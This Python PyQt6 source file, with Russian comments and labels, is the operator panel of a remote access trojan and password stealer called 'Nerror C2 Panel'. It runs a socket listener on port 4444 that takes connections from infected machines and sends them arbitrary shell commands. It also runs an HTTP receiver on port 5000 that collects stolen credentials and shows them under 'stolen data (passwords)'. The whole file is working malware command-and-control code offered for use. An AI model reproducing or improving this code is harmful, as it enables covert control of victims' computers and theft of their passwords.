import sys
import socket
import threading
import requests
from PyQt6.QtWidgets import *
from PyQt6.QtCore import Qt, pyqtSignal

class C2Panel(QMainWindow):
    client_connected = pyqtSignal(str, socket.socket)
    
    def __init__(self):
        super().__init__()
        self.setWindowTitle("Nerror C2 Panel")
        self.resize(900, 600)
        self.setStyleSheet("background-color: #0a0a0a; color: white; font-family: Consolas;")
        
        self.clients = {}
        self.selected_client = None
        
        # Вкладки
        tabs = QTabWidget()
        tabs.setStyleSheet("QTabBar::tab { background: #1a1a1a; color: white; padding: 10px; } QTabBar::tab:selected { background: #9b30ff; }")
        
        # Вкладка RAT
        self.rat_tab = QWidget()
        rat_layout = QHBoxLayout()
        
        # Левая панель (Список устройств)
        left_panel = QVBoxLayout()
        left_panel.addWidget(QLabel("Устройства:"))
        self.client_list = QListWidget()
        self.client_list.setStyleSheet("background: #111; color: #00ff00;")
        self.client_list.itemClicked.connect(self.select_client)
        left_panel.addWidget(self.client_list)
        rat_layout.addLayout(left_panel, 1)
        
        # Правая панель (Кнопки и консоль)
        right_panel = QVBoxLayout()
        
        btn_layout = QHBoxLayout()
        btn_cmd = QPushButton("Выполнить команду")
        btn_cmd.clicked.connect(self.cmd_prompt)
        btn_uninstall = QPushButton("УДАЛИТЬ RAT")
        btn_uninstall.setStyleSheet("background: red;")
        btn_uninstall.clicked.connect(self.uninstall_rat)
        btn_layout.addWidget(btn_cmd)
        btn_layout.addWidget(btn_uninstall)
        right_panel.addLayout(btn_layout)
        
        self.console = QTextEdit()
        self.console.setReadOnly(True)
        self.console.setStyleSheet("background: #000; color: #00ff00;")
        right_panel.addWidget(self.console)
        
        rat_layout.addLayout(right_panel, 3)
        self.rat_tab.setLayout(rat_layout)
        tabs.addTab(self.rat_tab, "RAT (Управление)")
        
        # Вкладка Стиллер
        self.stealer_tab = QWidget()
        stealer_layout = QVBoxLayout()
        self.stealer_console = QTextEdit()
        self.stealer_console.setReadOnly(True)
        self.stealer_console.setStyleSheet("background: #000; color: #ff00ff;")
        stealer_layout.addWidget(QLabel("Украденные данные (Пароли):"))
        stealer_layout.addWidget(self.stealer_console)
        self.stealer_tab.setLayout(stealer_layout)
        tabs.addTab(self.stealer_tab, "Stealer (Логи")
        
        self.setCentralWidget(tabs)
        
        # Запуск серверов
        threading.Thread(target=self.start_rat_server, daemon=True).start()
        threading.Thread(target=self.start_web_server, daemon=True).start()
        self.client_connected.connect(self.add_client)

    def start_rat_server(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(("0.0.0.0", 4444))
        s.listen(5)
        self.console.append("[*] RAT Server on port 4444")
        while True:
            c, addr = s.accept()
            self.client_connected.emit(addr[0], c)

    def start_web_server(self):
        # Простой приемник для стиллера
        from http.server import BaseHTTPRequestHandler, HTTPServer
        class Handler(BaseHTTPRequestHandler):
            def do_POST(self):
                length = int(self.headers['Content-Length'])
                data = self.rfile.read(length).decode()
                self.server.panel.stealer_console.append(f"--- Данные с {self.client_address[0]} ---\n{data}\n")
                self.send_response(200)
                self.end_headers()
        server = HTTPServer(('0.0.0.0', 5000), Handler)
        server.panel = self
        server.serve_forever()

    def add_client(self, ip, sock):
        self.clients[ip] = sock
        self.client_list.addItem(ip)
        self.console.append(f"[+] Подключен RAT: {ip}")

    def select_client(self, item):
        self.selected_client = item.text()

    def cmd_prompt(self):
        if not self.selected_client: return
        text, ok = QInputDialog.getText(self, "Команда", "Введите CMD команду:")
        if ok and text:
            try:
                sock = self.clients[self.selected_client]
                sock.send(text.encode())
                resp = sock.recv(4096).decode('utf-8', errors='ignore')
                self.console.append(f"> {text}\n{resp}")
            except Exception as e:
                self.console.append(f"[!] {e}")

    def uninstall_rat(self):
        if self.selected_client:
            sock = self.clients[self.selected_client]
            sock.send(b"uninstall")
            self.console.append(f"[-] Отправлена команда удаления для {self.selected_client}")

if __name__ == "__main__":
    app = QApplication(sys.argv)
    panel = C2Panel()
    panel.show()
    sys.exit(app.exec())
